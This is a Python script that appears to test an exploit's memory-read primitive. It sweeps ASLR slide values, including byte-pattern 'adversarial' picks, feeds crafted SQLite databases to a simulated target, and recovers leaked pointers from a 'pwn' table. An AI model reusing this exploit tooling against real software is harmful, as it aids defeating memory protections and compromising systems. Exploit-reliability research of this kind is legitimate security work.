#!/usr/bin/env python3
import json, os, random, sqlite3, struct, subprocess, sys
BASE = 0x5353a0
P0 = 0x1E41548F8
D = 2147483393
WORK = "/tmp/dyn-read"
KMAX = 4
rng = random.Random(99)
slides = [rng.randrange(0, 0xC000) * 0x4000 for _ in range(28)]
# adversarial selection over all s
adv = {"A:b2hi_b3hi_b4eq1": [], "B:b2hi_b3lo_b4eq1": [], "C:b1eqC8": [], "D:b2hi_b3hi_b4eq2": [], "E:b3hi_b4eq1_b1eq48": []}
for s in range(0, 0xC000):
    P = P0 + 0x4000 * s
    b = P.to_bytes(8, 'little')
    key = None
    if b[1] in (0x48, 0x08) and b[2] >= 0x80 and b[3] >= 0x80 and b[4] == 1: key = "A:b2hi_b3hi_b4eq1"
    elif b[1] in (0x48, 0x08) and b[2] >= 0x80 and b[3] < 0x80 and b[4] == 1: key = "B:b2hi_b3lo_b4eq1"
    elif b[1] == 0xC8: key = "C:b1eqC8"
    elif b[1] in (0x48, 0x08) and b[2] >= 0x80 and b[3] >= 0x80 and b[4] == 2: key = "D:b2hi_b3hi_b4eq2"
    elif b[1] in (0x48, 0x08) and b[3] >= 0x80 and b[4] == 1 and len(adv["E:b3hi_b4eq1_b1eq48"]) < 2: key = "E:b3hi_b4eq1_b1eq48"
    if key and len(adv[key]) < 2:
        adv[key].append(s * 0x4000)
for k, v in adv.items():
    print("adv", k, [hex(x) for x in v], file=sys.stderr)
    slides.extend(v)

def varint_bytes(v):
    out = []
    while True:
        out.append(v & 0x7f); v >>= 7
        if v == 0: break
    out.reverse()
    return bytes([x | 0x80 for x in out[:-1]] + [out[-1]])
def varint_len_at(b, k):
    n = 0
    while True:
        n += 1
        if k + n > len(b) or b[k + n - 1] < 0x80 or n >= 9: break
    return n

def run_read(P, k):
    buf = bytearray(64)
    buf[0:8] = struct.pack('<Q', P)
    buf[0x18:0x20] = struct.pack('<Q', 0x7F1234567800)
    buf[0x20:0x28] = struct.pack('<Q', 0x7F1234573C00)
    open(f"{WORK}/ptr.bin", "wb").write(buf)
    env = dict(os.environ, QMODE="offset")
    subprocess.run(["python3", f"{WORK}/gen_read.py", f"{WORK}/base_2048.db", f"{WORK}/sw.db", str(k),
                    "--static", hex(BASE)], cwd=WORK, env=env, check=True, capture_output=True)
    try: os.remove(f"{WORK}/sw_out.db")
    except FileNotFoundError: pass
    e2 = dict(os.environ, XZ_FAKE_FILE=f"{WORK}/ptr.bin")
    try:
        p = subprocess.run([f"{WORK}/sim_xz", "run", f"{WORK}/sw.db", f"{WORK}/sw_out.db"], cwd=WORK, env=e2,
                           capture_output=True, timeout=30)
    except subprocess.TimeoutExpired:
        return None
    if p.returncode != 0: return None
    try:
        con = sqlite3.connect(f"{WORK}/sw_out.db"); con.execute("PRAGMA writable_schema=ON")
        for (v,) in con.execute("select * from pwn"):
            if str(v).startswith("row:"):
                return (int(str(v)[4:]) - D) & 0xFFFFFFFFFFFFFFFF
    except Exception: return None
    return None

out = []
for s in slides:
    P = P0 + s
    b = P.to_bytes(8, 'little')
    got = {k: run_read(P, k) for k in range(KMAX + 1)}
    out.append({"slide": s, "P": P, "bytes": b.hex(), "got": {str(k): got[k] for k in got}})
    print("slide=0x%08X %s got: %s" % (s, b.hex(), " ".join("%d:%s" % (k, "rc" if got[k] is None else "%X" % got[k]) for k in range(KMAX + 1))), flush=True)
json.dump(out, open(f"{WORK}/sweep_results.json", "w"))
